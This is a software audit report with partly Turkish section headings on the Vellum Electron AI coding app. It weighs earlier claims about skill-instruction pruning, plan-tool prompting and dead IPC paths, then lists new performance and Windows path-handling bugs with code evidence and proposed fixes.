### run_skill-tool-output-budget-exemption — partly-true  ·  low / efor small
**Etki:** Two things, both small today, neither the one the claim described.

The one that bites: in a design session past 20k tokens, the vellum-design procedure is clipped to its opening paragraph four tool-iterations after it was loaded (8 messages ≈ 4 iterations of assistant + tool_result). What survives is rhetoric, not steps — I rendered it. The model keeps writing `.tsx` and `.css` with the contract gone, the `…[pruned N chars]` marker is the only signal and does not name the skill, `skillsLoaded` stops the gate from re-firing (agent.ts:2342), and there is no `forgetSkill` to mirror `forgetRead`. Reachable on this machine today, since `skill-gate.ts` forces the load before any UI write.

The one nobody has counted: after that first `run_skill`, five extra tool definitions (~750 tokens) ride every request for the session and cannot be pruned, because definitions are not history. It puts the session at 22 tools against a ceiling of 20 that only the static list is tested against.

From the claim as filed — a 34 KB body resent every turn — nothing. No skill that size exists in any directory the loader reads, and prune clips the one that does exist. The 256 KB `when: load` hole costs nothing: no shipped skill uses it.
**Kanıt:** Could not break (confirmed verbatim):
- `agent.ts:2716-2722` — `let finalContent = r.content; if (!TOOL_NO_TRUNCATE.has(resolvedName)) { ... }` and `agent.ts:2895-2899` — `new Set(['attempt_completion','ask_followup_question','run_skill'])`. Exemption real.
- `skills/loader.ts:489-516` — `resolve()` ends `return body;`, no length check. `tools/skill-tool.ts:175` — `content: formatSkillBody(...) + formatCheckOutput(results)`. No cap in.
- `prune.ts:74-113` — `pruneToolResults` maps every `b.type === 'tool_result'` with no tool-name filter; `KEEP_CHARS = 400` (:14), `MIN_PRUNE_CHARS = 700` (:16).
- `prune.ts:52` — `if (b.type !== 'tool_use' || b.name !== 'read_file') continue;` and `compactor.
**Düzeltme notu:** Their verdict survives on the core, but four specifics are wrong or missing, and the real per-turn cost is an object neither the claim nor their verdict named.

1. "Nothing tells the model" is false. `prune.ts:18-24` — `pruneText` returns `text.slice(0, KEEP_CHARS) + marker(...)` where `marker` is `` `\n…[pruned ${dropped} chars of stale tool output during compaction]` ``. A marker lands in the exact spot, inside the `<skill>` block. It does not name the skill or say to re-run it, and the gate c
**Çözüm taslağı:** Three, smallest first.

1. Make the clip legible. In `prune.ts`, `pruneText` takes the marker from the caller so a `tool_result` for `run_skill` gets "…[the skill's instructions were dropped from context — call run_skill again if you still need them]". The tool name is reachable: `readFilePathsById` already walks assistant `tool_use` blocks and skips everything but `read_file`; widen it to return a name-by-id map and key the marker on it.

2. Let the gate re-arm. `Compactor.forgetPrunedReads` gains a sibling that, when a pruned `tool_result` belonged to `run_skill`, calls back into the agent to drop that id from `skillsLoaded` (leaving `skillsRun` alone, so the skill's tools and turn-end che

### plan-not-proactive — never-true  ·  none / efor small
**Etki:** Nothing is lost. The capability is live and used where it belongs: the two multi-step sessions in the local history both kept a plan (3 and 6 calls), the dock renders it, and the loop hands unfinished steps back. The low absolute rate (9 of 828 tool_use blocks, 1.1%) is the designed behaviour, not a failure — `base.ts:152` tells the model "Skip it for a simple task. A two-step job with a plan on top of it is ceremony," and eight of the ten chats in the database are two-step jobs. The only measured harm around this tool points the other way: `evals/BASELINE.md:518-520` records gpt-oss:20b making 16 plan calls for a five-step task, which is why "never twice in a row" was added to the description and the generic prompt. Over-calling costs tokens; under-calling on trivial chats costs nothing.
**Kanıt:** **The claim's stated cause — "the prompt does not make the model reach for it" — is false, and was already false on the audit's own date (2026-09-17).**

Every family's prompt carries the instruction. `src/main/agent/prompts/base.ts:148-156`:
```
export function taskManagement(): string[] {
  return [
    '<task_management>',
    'Use `update_plan` for a task with more than about three steps. Send the COMPLETE list each time, with one step `in_progress` and the rest `pending` or `completed`. Call it when a step actually changes state — never twice in a row, never to restate the list in prose.',
    'Skip it for a simple task. A two-step job with a plan on top of it is ceremony.',
    'IMPORT
**Düzeltme notu:** `update_plan` is instructed in every prompt family (shared `taskManagement()` section, plus an explicit numbered step in the OpenAI and generic `<working>` blocks), is available in every mode via `capability: 'interact'`, is captured by the loop, is enforced by an end-of-turn nudge, is rendered by a mounted `PlanDock`, and is covered by a deliberately unprompted eval. In practice on this machine it IS called — 9 times in the persisted history, 6 of them today's workspace — and both chats with ge

### blame-doorless — still-open  ·  low / efor small
**Etki:** Nothing behavioural. No user has ever had a path to this in the shipped Hub UI — the one door was a Monaco gutter annotation that died with the IDE surfaces on 2026-07-01, and the product's standing rule says that surface is not coming back. Nobody is missing a feature they can name.

What is actually lost is reader time: ~45 lines of live wiring across five files in three processes that read as a working capability, so every audit, every refactor of the Git namespace, and every "what can the renderer do with git" question pays to re-derive that it is dead. This audit itself just spent a session on it, which is the whole measurable cost to date. No security angle: the handler is reachable only from our own renderer (the model cannot call IPC), args go to git as an argv array so nothing injects, and git itself refuses paths outside the repo even though `filePath` skips `workspace.resolvePath()`.
**Kanıt:** The chain exists and is complete:
- src/main/ipc/git.ts:40 — `ipcMain.handle(IPC.Git.BlameLine, async (_event, filePath: string, line: number): Promise<BlameLineResult | null> => {` with `git.raw(['blame','-L',`${line},${line}`,'--porcelain',filePath])`, parsed by `function parsePortcelain(raw: string): BlameLineResult | null {` at src/main/ipc/git.ts:448.
- src/shared/ipc-channels.ts:287 — `BlameLine: 'git:blame-line',`
- src/shared/types.ts:1271 — `export interface BlameLineResult {` (commitHash, author, authorTime, summary)
- src/preload/index.ts:587 — `blameLine: (filePath: string, line: number): Promise<BlameLineResult | null> =>` / `ipcRenderer.invoke(IPC.Git.BlameLine, filePath, line)
**Çözüm taslağı:** Two honest closes; the product's own rule picks the first.

(a) Delete the stump — matches the 2026-07-01 decision that removed its caller. Five one-hunk edits: the `ipcMain.handle` block and `parsePortcelain` in `registerGitHandlers` (src/main/ipc/git.ts, plus the `BlameLineResult` type import and the doc line in the header comment), `blameLine` from the `git:` object in preload/index.ts, `blameLine` from the `git` block of the hand-written `VellumCodeApi` in renderer/src/lib/host.ts (plus its type import), `BlameLine` from `IPC.Git` in shared/ipc-channels.ts, `BlameLineResult` from shared/types.ts. Nothing else compiles against any of them.

(b) Re-hang the door, if inline blame is wanted 

### semantic-index-no-yield — never-true  ·  none / efor small
**Etki:** Nothing. A user loses nothing today, because there is no stall to lose anything to: the main process is free between every file, the renderer is never blocked, and boot does not wait on the index. One factual note found while reading, deliberately NOT dressed up as a bug: `pipeline.ts:198` broadcasts `IPC.Index.Progress` on every iteration including skipped files, and grepping the whole renderer tree for that channel finds no subscriber at all — `src/preload/index.ts:845-846` exposes the listener and nothing in `src/renderer` ever registers one. So the per-file IPC is a serialize-and-discard on a channel nobody reads. That is a few thousand no-op messages spread across a walk that is already yielding between each one; it costs no visible time and is not worth a change on its own.
**Kanıt:** The boot kick-off is exactly where the claim says, and it is fire-and-forget, not awaited by boot:

`src/main/index.ts:746-749`
```
    // Kick off initial index if a workspace is already open.
    if (workspace.getRoot()) {
      void indexPipeline.runFullReindex();
    }
```
`void` on line 748 means the rest of `main/index.ts` boot (MCP manager at 760, chat persistence, API server) proceeds immediately; the walk runs on the event loop alongside everything else.

The walk itself yields at least once per file, unconditionally. `src/main/index/pipeline.ts:163-199`:
```
    for (const absPath of codeFiles) {
      if (this.cancelled) { ... }
      const relPath = this.relPath(absPath);
      s
**Düzeltme notu:** The boot index does yield, on every single file. `src/main/index/pipeline.ts:174` awaits `fs.readFile` from `node:fs/promises` before any hash comparison, which is a threadpool round trip and a real event-loop boundary — so the loop hands control back once per file even in the all-cached case where no embedding happens. Changed files yield again per batch at `pipeline.ts:316`. The whole walk is started with `void` at `src/main/index.ts:748`, so it never blocks boot either. The audit's own later 

### fts-backfill-blocks-boot — still-open  ·  low / efor small
**Etki:** Today, nothing a human can feel. Both real databases on this machine are small — 875 messages (prod) and 753 (dev) — and the block costs well under a millisecond per boot. The 76 MB and 631 MB file sizes are free pages and `vec_index`, not messages: `SUM(LENGTH(content_blocks))` is only 1.25 MB and 1.5 MB.

What a user loses is conditional and future: the cost is quadratic in history size and recurs on every boot. At 10k messages the main process stalls ~190 ms on first upgrade and ~50 ms on each later boot; at 50k it is 6.4 s once and ~240 ms forever after. Because the stall lands after `createWindow()` but before ~30 handler registrations, what it delays is the renderer's opening `window.api.*` invokes, not first paint — the window is up and unresponsive rather than absent, which is the worse-looking failure. This user is roughly 300 messages/month, so 10k is ~2.5 years away and 50k is out of reach. It is a real defect in a cold path, not a live complaint.
**Kanıt:** The code is unchanged since 2026-07-05 (`git log -1 -- src/main/persistence/db.ts` → `97182880 2026-07-05`), so nothing has closed this since the audit.

**It is synchronous and on the boot path.** `C:\Users\oguz\Desktop\vellum-tweaks\src\main\persistence\db.ts:51-59`:
```ts
export function getDb(): Database.Database {
  if (dbInstance) return dbInstance;
  ...
  migrate(dbInstance);
```
`migrate()` ends in the backfill block, `db.ts:164-200`:
```ts
const ftsCount = (db.prepare('SELECT COUNT(*) AS n FROM messages_fts').get() as { n: number }).n;
const msgCount = (db.prepare('SELECT COUNT(*) AS n FROM messages').get() as { n: number }).n;
if (ftsCount < msgCount) {
  const BATCH = 500;
  ...

**Çözüm taslağı:** In `migrate()` (`src/main/persistence/db.ts`), delete the `for(;;)` / `LIMIT ?` loop and do one scan into one transaction — measured 465 ms instead of 4,861 ms at 50k, and it removes the misleading comment at the same time. Two cheap improvements alongside it: (1) make the guard honest — either skip empty bodies in the backfill the way `ChatPersistence.appendMessage` does, or drop the `if (body)` there, so `ftsCount < msgCount` stops being true after every session and the common boot does no scan at all; (2) if the one-shot scan is still judged too long for a giant history, move the call out of `migrate()` and have `main/index.ts` schedule it after the handler registrations finish, since sea

### llmAudit.onRecorded — still-open  ·  low / efor small
**Etki:** From the dark broadcast itself: nothing any user can perceive. One debounced IPC message per LLM request, capped at one flush per second and skipped entirely when the window is gone, arrives in a renderer with no listener. Every number derived from that data reaches the screen over PulseAggregator's own onRecord subscription, so no information is lost — only a redundant send is paid for. As a maintenance cost it is already contained: a test names it, asserts it exactly, and fails the moment a fourteenth appears.

What a user actually loses sits one line over, and it is small but real: `/audit` is a visible slash command promising "Open the LLM audit log settings tab", and typing it opens the Settings modal onto an empty content pane with no nav row selected and no error. For a privacy feature whose premise is that every outbound request can be inspected, the only working surfaces are `/audit-export` (dump JSON to clipboard) and `/audit-clear` (wipe it). A user who wants to look gets a blank panel and no explanation.
**Kanıt:** EVERY REFUTATION ATTEMPT FAILED. Their verdict survives intact.

(1) Hunted for a caller they missed — none exists.
Repo-wide grep for `onRecorded` (all .ts/.tsx, node_modules excluded) returns exactly the 4 hits they named: src/preload/index.ts:1442 (declaration), src/renderer/src/lib/host.ts:656 (type declaration), src/shared/ipc-wiring.test.ts:272 and :282 (the debt list). I additionally checked the escape hatches their grep would have missed:
- Raw channel string `'llm-audit:recorded'` appears in only 3 places, all declarations/build output: src/shared/ipc-channels.ts:930, out/main/index.js:1100, out/preload/index.js:901. No renderer source uses the literal to bypass the bridge.
- `IPC.L
**Düzeltme notu:** Only two refinements, neither of which changes the verdict. (a) Their framing "the last remaining blind broadcast" is true but rests on a test whose coverage they did not establish — the test can only see preload members named on*/once*, and has no check at all for a channel main sends that the preload never bridges. I verified both gaps are empty (0 and 0), which is what actually makes "last remaining" a fact rather than an artifact of the matcher. (b) The unvalidated tab string is worse by one
**Çözüm taslağı:** Two independent fixes; neither is a viewer.

Dark broadcast — delete the path rather than build a listener, since PulseAggregator already carries every number a user sees. Remove the debounce/flush block in registerLLMAuditHandlers (src/main/ipc/llm-audit.ts:34-55, keeping the List/Clear/ExportJson/ExportCsv handlers), the `onRecorded` member in src/preload/index.ts:1442, the declaration at src/renderer/src/lib/host.ts:656, and the `Recorded` constant at src/shared/ipc-channels.ts:930. Required follow-through: empty KNOWN_DARK_BROADCASTS at src/shared/ipc-wiring.test.ts:282 — the assertion is exact equality, so it fails if the list still names a bridge that no longer exists, and the "keeps n

### session-sources-orphan — still-open  ·  low / efor small
**Etki:** Nothing reaches a user, and their impact call survives intact. The write half of what this file did is on screen every settled turn via `TurnFilesCard`; the read half is gone and nobody has asked for it back since 2026-08-17. The whole cost is to the repo and to the next reader: 5 tests on every `npm run test:web`, one module in every `npm run typecheck` and renderer bundle, 24 dead CSS selectors, and 77 translated strings the type system forces all 11 locales to keep. The concrete failure mode is the one they named and I agree with — the file reads as a plausible, tested, documented helper, so someone wires it up and silently collects nothing for nine of its twelve tool names. That is a trap, not a defect; it costs one future session, not any user session.
**Kanıt:** VERDICT UPHELD — the file is an orphan today. Three pieces of their evidence are wrong, one cost they understated.

## Refutation attempts that FAILED (their fact holds)

Whole-repo grep, node_modules/out/release excluded, for both export names:
```
./src/renderer/src/lib/session-sources.test.ts:2:import { collectSources } from './session-sources';
./src/renderer/src/lib/session-sources.ts:4:export interface SessionSource {
./src/renderer/src/lib/session-sources.ts:51:export function collectSources(...)
./.vellum/brain/symbols.md:1997-1998   (generated symbol dump)
```
- No barrel: `ls src/renderer/src/lib/index.ts` → does not exist.
- No dynamic import, no re-export, no string-key indirecti
**Çözüm taslağı:** Delete, do not repair — the read half has no consumer and the write half is already served. Remove `src/renderer/src/lib/session-sources.ts` and `session-sources.test.ts`; drop the `/* === Pinned summary ... */` block in `src/renderer/src/styles/globals.css` (:14918 through the last `.vlm-planpin-*` rule); remove the 7 `psum.*` keys from all 11 files in `src/renderer/src/i18n/` (delete from `en.ts` first — `TranslationKey` is derived from it, so `npm run typecheck` then names every locale still carrying one). Regenerate `.vellum/brain/symbols.md` if anything regenerates it. If instead someone wants the session-wide "files this agent touched" view back, that is a new component over `useChat.t

### skill-body-unbounded — partly-true  ·  low / efor small
**Etki:** Almost nothing today from the claimed defect. The one skill that actually lands in history on a normal task is vellum-design (forced by `skill-gate.ts` before any `.tsx`/`.css` write) at ~1.2k tokens against a measured ~13.6k median turn, and it stops being resent as soon as prune fires.

What a user can actually lose is the opposite of the claim: in a long design session the procedure is silently clipped to 400 characters mid-task by `pruneToolResults`, and nothing tells the model. There is no equivalent of the read_file mitigation — `Compactor.forgetPrunedReads` (compactor.ts:227-234) only calls `fileStateTracker.forgetRead` for `read_file` paths, and `readFilePathsById` (prune.ts:48-57) explicitly matches `b.name !== 'read_file'` and skips everything else. The skill gate will not re-fire either: `agent.ts:2342` adds the id to `skillsLoaded` and `gatingSkill` reads that set, so the refusal is once per session. The model keeps writing UI with the design contract gone from its context and no signal that it went.

The 256 KB load-check hole costs nobody anything yet — no shipped skill uses `when: load`. It would bite the first user who writes one around a test run or a linter.
**Kanıt:** The exemption is real and unchanged.

`src/main/agent/agent.ts:2716-2722`:
```
      let finalContent = r.content;
      if (!TOOL_NO_TRUNCATE.has(resolvedName)) {
        const store = this.deps.toolOutputStore;
        finalContent = store
          ? (await store.bound(r.content, tu.id)).content
          : truncateToolOutput(r.content);
      }
```
`src/main/agent/agent.ts:2895-2899`:
```
const TOOL_NO_TRUNCATE: Set<string> = new Set([
  'attempt_completion',
  'ask_followup_question',
  'run_skill',
]);
```
So a run_skill result never reaches `truncateToolOutput` and is never written to `ToolOutputStore`.

No cap on the way in either. `src/main/skills/loader.ts:490-516` — `resolve()` su
**Düzeltme notu:** Two corrections. (1) The body is not resent forever: `pruneToolResults` has no tool-name filter, so the skill body is clipped to 400 chars once it ages past the 8-message tail and the chat crosses 60% fill or 20k tokens (prune.ts:14-23,74; compactor.ts:83,93,203). The cost is bounded by the compactor, not by the tool budget — which means the exemption's stated reason at agent.ts:2890-2894 ("a skill body is an instruction the model has to receive whole; a truncated procedure is worse than none") 
**Çözüm taslağı:** Two small, separate changes.

1. Cap the load-check output where its sibling already is: in `formatCheckOutput` (`src/main/tools/skill-tool.ts`), reuse the tail-keeping `trim()` shape from `src/main/agent/skill-checks.ts` (4,000 chars, tail preferred because runners put the summary last) instead of `r.output.trim()`. Export the existing helper rather than writing a second one.

2. Decide the body question honestly instead of leaving two contradictory policies. Either drop `'run_skill'` from `TOOL_NO_TRUNCATE` in `src/main/agent/agent.ts` and let it bound like everything else — `ToolOutputStore.bound` keeps the full text recoverable at `//tool-output/<file>`, so a clipped procedure names wher

## 2) Yeni tarama — 12 boyut, 80 bulgu

### The busy indicator animates `left`, the one layout-driven keyframe in the stylesheet, and it runs for the entire duration of every streaming turn  ·  medium / efor small
`src/renderer/src/styles/globals.css:14611`
**Kanıt:** `.vlm-composer-busy-line::after, .vlm-busy-line::after { position: absolute; top: 0; left: -30%; width: 30%; height: 100%; … animation: vlm-busy-drift 2.2s cubic-bezier(0.4,0,0.6,1) infinite; }` with `@keyframes vlm-busy-drift { to { left: 100%; } }` (14613-14615). A scan of all 17k lines of globals.css finds this is the ONLY keyframe block that touches a layout property — every other animation in the file is transform/opacity/background-position. The file even states the rule it breaks, at `vlm-slot-roll-in` (11505-11509): "Transform, scale and opacity are all the compositor's own work, so wh
**Nasıl patlar:** Any agent turn: `useChat.busy` goes true at `turn-started` and stays true until the final `turn-end`, so for the whole run (seconds to minutes) Chromium must run a main-thread style-recalc + layout + paint pass for this pseudo-element on every single frame — 60 forced layout passes per second, on the same main thread that is draining the 50-200 chunk/s agent-event queue, re-parsing the streaming markdown tail at 25 Hz and re-measuring the virtualised turn. `left` is not compositable, so none of 
**Taslak:** Replace the `left` keyframe with a transform one: keep `left: 0; width: 30%` static and animate `transform: translateX(-100%) → translateX(333%)`, adding `will-change: transform`. Add `contain: layout paint` to `.vlm-composer-busy-line` / `.vlm-busy-line` as belt-and-braces, matching `.vlm-run-slot` (globals.css:11482).

### The subagent event queue is rAF-buffered but never merged, so a streaming child does one Zustand write per chunk where the parent chat does one per frame  ·  medium / efor small
`src/renderer/src/stores/subagents.ts:61`
**Kanıt:** `const flush = (): void => { raf = 0; const drained = queue.splice(0); const apply = useSubagents.getState().applyEvent; for (const { subagentId, event } of drained) apply(subagentId, event); };` — the drained array goes straight into a per-event loop. The doc comment above it (line 45) claims parity it does not have: "Delta events are rAF-coalesced (a running subagent streams deltas at network speed — same throttle as the main chat in App.tsx)." The main chat is no longer just throttled: `App.tsx:428` drains through `const drained = mergeDeltas(eventQueue.splice(0));` precisely because "React
**Nasıl patlar:** A `multitask` turn with three `new_task` children (or a single `explore` child on a fast route) streaming 200 chunks into one frame: `applyEvent` runs 200 times, each one calling `reduceChatEvent` → `mutateLastAssistant` (`state.turns.slice()`) → `pushTextBlock` (`[...body.slice(0,-1), {...}]`) → a fresh `{...s.transcripts}` object, and each one notifies every `useSubagents` subscriber — `MessageBubble` (one per visible assistant turn, ~8 with overscan), `SubagentBadge`, every `SubagentRow` and 
**Taslak:** `import { mergeDeltas } from '../lib/merge-deltas'` and drain per subagent id: group `drained` by `subagentId`, run `mergeDeltas` over each group's events, then apply. Update the stale comment at line 45 to say merged, not just coalesced.

### Popover re-measures synchronously inside a capture-phase window scroll listener, unthrottled — and the timeline fires a scroll event every frame while a turn streams  ·  medium / efor small
`src/renderer/src/components/Popover.tsx:193`
**Kanıt:** `const onChange = (): void => place(); window.addEventListener('resize', onChange); window.addEventListener('scroll', onChange, true);` — capture phase on `window`, so it fires for every scrollable element in the app, and `place()` (line 78-90) does two layout reads per call: `const trigger = anchorEl?.getBoundingClientRect();` and `const popHeight = pop.offsetHeight;`. It is neither passive nor coalesced. The ResizeObserver path 15 lines above it (170-180) *is* rAF-coalesced, with the reason spelled out: "Coalesce bursts via rAF — without this, a 300-row list reshuffling caused dozens of Resi
**Nasıl patlar:** The reader types `/` or `@` in the composer to queue a steering message while the agent is mid-turn — `SlashDropdown.tsx:145` / `MentionDropdown.tsx:372` mount a `<Popover>`. From that moment until they dismiss it, every frame of the stream produces a timeline scroll event that bubbles to this capture listener and runs `getBoundingClientRect()` + `offsetHeight` synchronously: ~120 layout reads per second added to the hot path, for a popover anchored to a composer element that has not moved. The 
**Taslak:** Coalesce this listener the way the ResizeObserver above it already is — a `pending` rAF guard around `place()` — and add `{ passive: true }`. Optionally skip entirely when the scroll target does not contain `anchorEl`.

### The streaming diff body keys a sliding tail window by array index, so every visible row's text changes on every chunk  ·  medium / efor small
`src/renderer/src/components/StreamingFilePreview.tsx:89`
**Kanıt:** `const shown = streamOverflow ? lines.slice(-STREAM_ROW_CAP) : …` (line 58-62) followed by `{shown.map((line, i) => { … return (<div key={i} className={...}><span className="vlm-diff-line-no">{line.no ?? ''}</span><span className="vlm-diff-line-sig">{sigil}</span><span className="vlm-diff-line-text">{line.text || '​'}</span></div>); })}`. `i` is the index inside the *sliced* window, not the line's identity, and the window slides by however many lines arrived this frame.
**Nasıl patlar:** The agent writes a file longer than `STREAM_ROW_CAP` (220 lines) and the reader has that step open — either by clicking it mid-write (`StepRow` passes `forceOpen`, ExploreGroup.tsx:322) or with the `vellum:tool-auto-expand-diffs` preference on. Once `lines.length > 220` the tail window shifts every chunk, so key `0..219` each map to a different source line on every frame: React re-renders all 220 rows and patches 660 text nodes per frame instead of unmounting a handful at the top and mounting a 
**Taslak:** Key by line identity rather than window position — e.g. compute the absolute offset `const base = streamOverflow ? lines.length - shown.length : 0` and use `key={base + i}`, so unchanged rows keep their DOM nodes and only the new tail rows mount.

### computePlanView copies and rescans the whole assistant answer on every frame of every streaming turn, for a value discarded unless the session is in plan mode  ·  low / efor small
`src/renderer/src/lib/plan-turn.ts:27`
**Kanıt:** `export function computePlanView(text, inPlanMode, streaming) { const stripped = text.split(PLAN_READY_MARKER).join(''); const hasMarker = text.includes(PLAN_READY_MARKER); … const planText = stripped.trimEnd(); return { isPlanTurn, isApprovedPlanTurn, planText, visibleText: … }; }` — the split/join runs unconditionally, before anything checks `inPlanMode` or `hasMarker`. It is called unmemoised from the body of the streaming turn's component: `MessageBubble.tsx:82` — `const { isPlanTurn, isApprovedPlanTurn, planText } = computePlanView(turn.text ?? '', permissionMode === 'plan', turn.streamin
**Nasıl patlar:** An ordinary agent turn (permission mode `bypass-permissions`, which CLAUDE.md names as the app's default, and no `[PLAN_READY]` anywhere) producing a 60 KB answer: at the ~60 Hz flush rate this allocates a full 60 KB copy of the answer and scans it twice, every frame, for ~7 MB/s of garbage and ~14 MB/s scanned — then throws `planText` away because `isPlanTurn` and `isApprovedPlanTurn` are both false. The cost grows linearly with the answer, so it is worst exactly at the end of a long reply wher
**Taslak:** Early-out before touching the string: `const hasMarker = text.includes(PLAN_READY_MARKER); if (!hasMarker && !inPlanMode) return { isPlanTurn:false, isApprovedPlanTurn:false, planText:'', visibleText:text };` — or hoist the call in MessageBubble into a `useMemo` keyed on `[turn.text, permissionMode, turn.streaming]`.

### SubagentRow re-derives the child's whole step list, its last text and its live step on every delta, with two of the three unmemoised  ·  low / efor small
`src/renderer/src/components/chat/SubagentRow.tsx:76`
**Kanıt:** `const transcript = useSubagents((s) => s.transcripts[subagent.id]);` (line 64) — the store replaces that object on every applied delta (subagents.ts:31-39). Then: `const steps = useMemo(() => stepsOf(transcript), [transcript]);` — memo keyed on an identity that changes every delta, so it never holds; `const result = subagent.result?.trim() || lastText(transcript);` (line 77) and `const step = live ? liveStepOf(transcript) : null;` (line 81) — neither memoised. `stepsOf` walks every turn and every `toolCallIds` entry (lines 40-51), `lastText` walks the turns backwards (53-60), and `liveStepOf`
**Nasıl patlar:** An `explore` child 40 calls into its survey, its row visible in the transcript: every text chunk it streams replaces `transcripts[id]`, and the row rebuilds all three derivations — a 40-element `Object.values` allocation, a full turn walk for `stepsOf` and another for `lastText` — because one character of prose arrived. With the row expanded it also re-runs `describeToolEvent` for all 40 rows. Compounds with the unmerged queue above: the derivations are per render (per frame), but the store chur
**Taslak:** Key the memo on something narrower than transcript identity — the call-id/status signature, the way `ExploreGroup`'s `shapeKey` does (ExploreGroup.tsx:382) — and wrap `lastText`/`liveStepOf` in `useMemo` on the same key.

### Every stdio MCP server whose command is `npx` (the standard Claude-Desktop shape) fails to spawn on Windows, because the SDK spawns with shell:false and Node will not launch a .cmd shim that way.  ·  high / efor small
`src/main/mcp/manager.ts:453`
**Kanıt:** `return new StdioClientTransport({ command: config.command, args: config.args ?? [], ... })` — and five lines below, the comment that shows the team believed this already worked: "Passing `env` alone hands the process an environment with no PATH, which on Windows means `npx` cannot even be found — the classic 'server exits immediately with no output' report." The PATH half was fixed; the spawn half was not. `@modelcontextprotocol/sdk/dist/cjs/client/stdio.js:79` spawns with `shell: false`. Verified on this machine (Node 24; Electron 43 ships Node 22, same behaviour): `spawn('npx', ['--version'
**Nasıl patlar:** A user pastes the canonical config into `.vellum/mcp.json` or `userData/mcp.json`: `{"filesystem":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem","."]}}`. `connectServer` → `StdioClientTransport.start()` → `spawn('npx', …, {shell:false})` → ENOENT. The server never connects; the McpConnectionsOverlay shows it errored with a spawn message that names PATH, sending the user to fix an environment variable that is already correct. Since `command: 'npx'` is how essentially ever
**Taslak:** Resolve the command on win32 before handing it to the SDK: if `where.exe <command>` returns a `.cmd`/`.bat`, spawn `process.env.ComSpec` with `['/d','/s','/c', command, ...args]` (or pass the resolved `.exe` when there is one). Add a test that asserts the transport's effective argv for `command:'npx'` on win32 is a cmd.exe invocation, not a bare `npx`.

### `WorkspaceService.resolvePath` rejects two path spellings Windows produces every day — MSYS `/c/...` and a differently-cased drive letter — while the write path next door already translates and case-folds both.  ·  high / efor small
`src/main/workspace/service.ts:207`
**Kanıt:** `if (resolved !== rootCanon && !resolved.startsWith(rootCanon + sep)) { throw new Error(\`Path "${relOrAbs}" escapes the workspace root.\`) }` — a case-sensitive `startsWith`, with no shell-path translation. Compare `src/main/workspace/write-scope.ts:40`, whose comment describes exactly this bug being fixed for writes: "The agent's shell is Git Bash, so the paths it SEES are `/c/Users/oguz/…` (MSYS) … Hand one of those to `path.resolve` on Windows and it becomes `C:\c\Users\oguz\…` … which is how a file the agent was writing INTO its own session folder came back as 'outside the project folder'
**Nasıl patlar:** The agent runs `execute_command "pwd"` in Git Bash, gets `/c/Users/oguz/Desktop/vellum-tweaks`, and calls `read_file` with `/c/Users/oguz/Desktop/vellum-tweaks/package.json` — a spelling the tool schema invites (`'Path to the file, relative to workspace root or absolute.'`, file-ops.ts:557). resolveReadPath → resolvePath → `C:\c\Users\…` → "escapes the workspace root", for a file at the centre of the project. Second trigger, no shell involved: root is stored as `C:\Users\oguz\Desktop\vellum-twea
**Taslak:** Run `fromShellPath` at the top of `resolvePath` (it already no-ops off win32), and compare with the case-folding `isUnder` helper from write-scope instead of a bare `startsWith` on win32. Both checks — lexical and post-canonicalise — need it. Test: root `C:\a\b`, inputs `/c/a/b/x.ts` and `c:\A\B\x.ts`, both resolve rather than throw.

### The CLI looks for the auto-installed PortableGit in a directory the installer never writes to, so on a Windows box with no Git the CLI silently runs cmd.exe while its own prompt tells the model the shell is PowerShell.  ·  medium / efor small
`src/cli/bridge/shell-runner.ts:52`
**Kanıt:** CLI candidate: `path.join(process.env['LOCALAPPDATA'] ?? '', 'vellum-code', 'PortableGit', 'bin', 'bash.exe')`. Installer: `src/main/setup/portable-git.ts:48` `path.join(app.getPath('userData'), 'portable-git')` + `:52` `path.join(portableGitDir(), 'bin', 'bash.exe')` — i.e. `%APPDATA%\vellum-code\portable-git\bin\bash.exe` (Roaming, lowercase-hyphen). Different root, different folder name; they can never match. Verified on this machine: `%APPDATA%\vellum-code` exists, `%LOCALAPPDATA%\vellum-code` does not exist at all. Meanwhile the prompt's shell line comes from a THIRD list: `agent.ts:1454`
**Nasıl patlar:** Windows machine with no Git for Windows — the exact case portable-git exists for. The desktop app installs PortableGit to `%APPDATA%\vellum-code\portable-git` and works. The user then runs `vellum task "add a trailing newline to every root .md file"`: `agentShell()` finds no candidate and falls to `cmd.exe` (shell-runner.ts:77), while `agentShellDialect()` finds `powershell.exe` via `whichSync` and the system prompt says PowerShell (system.ts:183). The model writes PowerShell, cmd.exe rejects it
**Taslak:** Make one function own the answer. Export `gitBashCandidates()` from a dependency-free module both halves import, and have the portable-git entry come from a single shared path helper rather than three hand-written joins. Failing that, at minimum make the CLI's candidate `path.join(process.env['APPDATA'] ?? '', 'vellum-code', 'portable-git', 'bin', 'bash.exe')` and have `agentShellDialect()` in the CLI report shell-runner's `dialect` instead of its own guess. Test: assert the installer's target p

### The generic LSP client builds `rootUri` as `file://` + a Windows path, so the drive letter becomes the URI authority and no language server sees a valid workspace root.  ·  medium / efor small
`src/main/lsp/lsp-client.ts:269`
**Kanıt:** `const rootUri = \`file://${this.workspaceRoot.replace(/\\/g, '/')}\`;` — on Windows `C:\Users\oguz\Desktop\vellum-tweaks` becomes `file://C:/Users/oguz/Desktop/vellum-tweaks`, which parses as host `c:` and path `/Users/oguz/…`. The correct form needs the third slash. Two lines of evidence that this is an oversight, not a choice: the same value is used for `workspaceFolders[0].uri` on the next line, and the sibling that converts every OTHER path does it properly — `src/main/lsp/lsp-host.ts:131` `return url.pathToFileURL(filePath).href;` (which yields `file:///c:/…`). So `initialize` announces 
**Nasıl patlar:** A user opens a `.py` file with pyright installed, or a `.go` file with gopls. `LspClient.start()` sends `initialize` with `rootUri: "file://C:/Users/oguz/Desktop/proj"`. A server that validates URIs rejects it outright; one that parses it leniently resolves the root to `\\c:\Users\oguz\Desktop\proj` (UNC host `c:`), indexes nothing, and answers every `previewDiagnostics` with an empty set. The agent's edit-time feedback loop for every non-TypeScript language reports "this edit introduced nothing
**Taslak:** `const rootUri = pathToFileURL(this.workspaceRoot).href;` — the same call lsp-host already uses. Add a test asserting the initialize params' rootUri starts with `file:///` and round-trips through `fileURLToPath` back to the root.

### `resolveBinary` takes the FIRST line of `where.exe`, which on Windows is the extensionless POSIX shim, and the resulting spawn failure lands on a ChildProcess with no 'error' listener.  ·  medium / efor small
`src/main/lsp/server-registry.ts:100`
